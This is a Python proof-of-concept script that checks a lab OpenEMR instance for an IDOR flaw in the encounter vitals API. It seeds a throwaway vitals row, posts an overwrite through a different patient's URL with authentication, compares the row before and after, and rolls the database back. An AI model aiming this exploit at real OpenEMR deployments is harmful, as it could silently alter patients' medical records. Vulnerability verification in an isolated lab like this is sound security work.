#!/usr/bin/env python3
"""
CVE-2026-25744 - OpenEMR < 8.0.0.2 encounter vitals API IDOR (destructive; snapshot/restore)

POST /api/patient/:pid/encounter/:eid/vital accepts an `id` in the request BODY and treats the
request as an UPDATE of that form_vitals row, with NO verification that the row belongs to
:pid/:eid. So any authenticated user with encounters/notes permission can overwrite ANY vitals
row by supplying its id (CWE-639).

Confirm (seeded throwaway row, rolled back): snapshot form_vitals + forms -> seed a victim vital
for pid=VICTIM with pulse=70 -> POST to a DIFFERENT patient's URL (pid=ATTACKER_URL) with the
victim's vital id in the body and pulse=199 -> read the row back: a changed pulse (and possibly a
reassigned pid) proves the missing ownership check -> restore the tables. No real patient data is
touched.

NOTE: the POST/body-id vector follows the CVE advisory text; it has not yet been confirmed
against a lab target. On failure the HTTP response body is printed for diagnosis.

Needs playwright (OAuth bearer helper). If the launching interpreter lacks it, the PoC re-execs
itself under one that has it: AMENDER_PYTHON if set, else the lab playwright venv.
"""
import importlib.util
import json
import os
import subprocess
import sys

PLAYWRIGHT_PYTHONS = [
    os.environ.get("AMENDER_PYTHON", ""),
    "/home/rezwan/openemr-lab/.amender-bvenv/bin/python",
]


def ensure_playwright():
    """Re-exec under an interpreter that can import playwright and requests, if this one cannot."""
    if importlib.util.find_spec("playwright") and importlib.util.find_spec("requests"):
        return
    for py in PLAYWRIGHT_PYTHONS:
        if not py or not os.access(py, os.X_OK):
            continue
        try:
            probe = subprocess.run([py, "-c", "import playwright.sync_api, requests"],
                                   capture_output=True, timeout=30)
        except (OSError, subprocess.TimeoutExpired):
            continue
        if probe.returncode == 0:
            print(f"[*] re-running under playwright interpreter: {py}", flush=True)
            os.execv(py, [py, os.path.abspath(__file__)] + sys.argv[1:])
    print("[-] environment error: no interpreter with playwright and requests found "
          f"(current: {sys.executable}). Install playwright there or set AMENDER_PYTHON.")
    sys.exit(3)


# Must run before the third-party imports below, and before any DB snapshot/seed is made.
if __name__ == "__main__":
    ensure_playwright()

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer
import db_snapshot as dbs

VICTIM = 1001          # victim patient (seeded vital belongs here)
ATTACKER_URL = 777001  # patient id the attacker names in the URL path (not the owner)
VID = 900001           # throwaway vital row id
SCOPE = "openid offline_access api:oemr user/vital.read user/vital.write user/encounter.read user/encounter.write"
# forms is included because a POST handled as an INSERT (e.g. on a patched build) may add a forms row
TABLES = ["form_vitals", "forms"]


def main():
    import argparse
    ap = argparse.ArgumentParser()
    # The pipeline passes the short flags (-t/-u/-P). Without these aliases parse_known_args()
    # silently dropped them and the PoC always ran against the default target.
    # Default: 8.0.0.1 lab build (vulnerable, < 8.0.0.2); the old :8085 lab no longer exists.
    ap.add_argument("-t", "--target", default="http://localhost:8090")
    ap.add_argument("-u", "--user", default="admin")  # needs encounters/notes role
    ap.add_argument("-P", "--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    a, _ = ap.parse_known_args()
    # The OAuth token audience must match site_addr_oath, which uses 'localhost'.
    a.target = a.target.rstrip("/").replace("://127.0.0.1", "://localhost")
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    dbc = dbs.DB_CONTAINER.get(port)
    if dbc is None:
        print(f"[-] no lab DB container registered for port {port} in logs/lab_targets.json "
              f"(known ports: {sorted(dbs.DB_CONTAINER)})")
        return 3

    def q(sql):
        return dbs._sh(dbc, "mysql -uroot -proot openemr -N -e " + dbs._q(sql)).stdout.strip()

    dbs.snapshot(port, TABLES)
    try:
        q(f"DELETE FROM form_vitals WHERE id={VID}")
        dbs._sh(dbc, "mysql -uroot -proot openemr -e " + dbs._q(
            f"INSERT INTO form_vitals (id,date,pid,user,groupname,authorized,activity,pulse) "
            f"VALUES ({VID}, NOW(), {VICTIM}, 'admin', 'Default', 1, 1, 70)"))
        before = q(f"SELECT CONCAT(pid,'|',pulse) FROM form_vitals WHERE id={VID}")

        r = get_bearer(a.target, a.user, a.password, scope=SCOPE)
        if not r["ok"]:
            print("[-] bearer failed:", r); return 3
        h = {"Authorization": "Bearer " + r["access_token"], "Content-Type": "application/json"}
        # The vulnerable input is the body `id`, sent to the create (POST) route.
        url = f"{a.target}/apis/default/api/patient/{ATTACKER_URL}/encounter/999/vital"
        resp = requests.post(url, headers=h, data=json.dumps({"id": VID, "pulse": "199"}),
                             verify=False, timeout=30)
        after = q(f"SELECT CONCAT(pid,'|',pulse) FROM form_vitals WHERE id={VID}")
        print(f"[proof] vital id={VID} (owner pid={VICTIM}) before={before} ; "
              f"POST body id={VID} via URL pid={ATTACKER_URL} -> http {resp.status_code} ; after={after}")
        ap_, pulse = (after.split("|") + ["", ""])[:2]
        pulse_is_199 = pulse not in ("", "70", "70.000000") and str(float(pulse or 0)) == "199.0"
        idor = (str(ATTACKER_URL) == ap_) and pulse_is_199
        tampered = pulse_is_199
        if idor:
            print("[+] CVE-2026-25744 CONFIRMED - vital updated by body id with URL patient mismatch: "
                  "row reassigned to the attacker-named patient AND value overwritten (no ownership "
                  "check). Rolled back.")
            return 0
        if tampered:
            print("[+] CVE-2026-25744 CONFIRMED - vitals row overwritten by body id via a non-owning "
                  "URL (value changed; missing ownership check). Rolled back.")
            return 0
        print("[-] response body:", resp.text[:500])
        print("[-] not confirmed (vital unchanged)"); return 2
    finally:
        dbs.restore(port, TABLES)


if __name__ == "__main__":
    sys.exit(main())
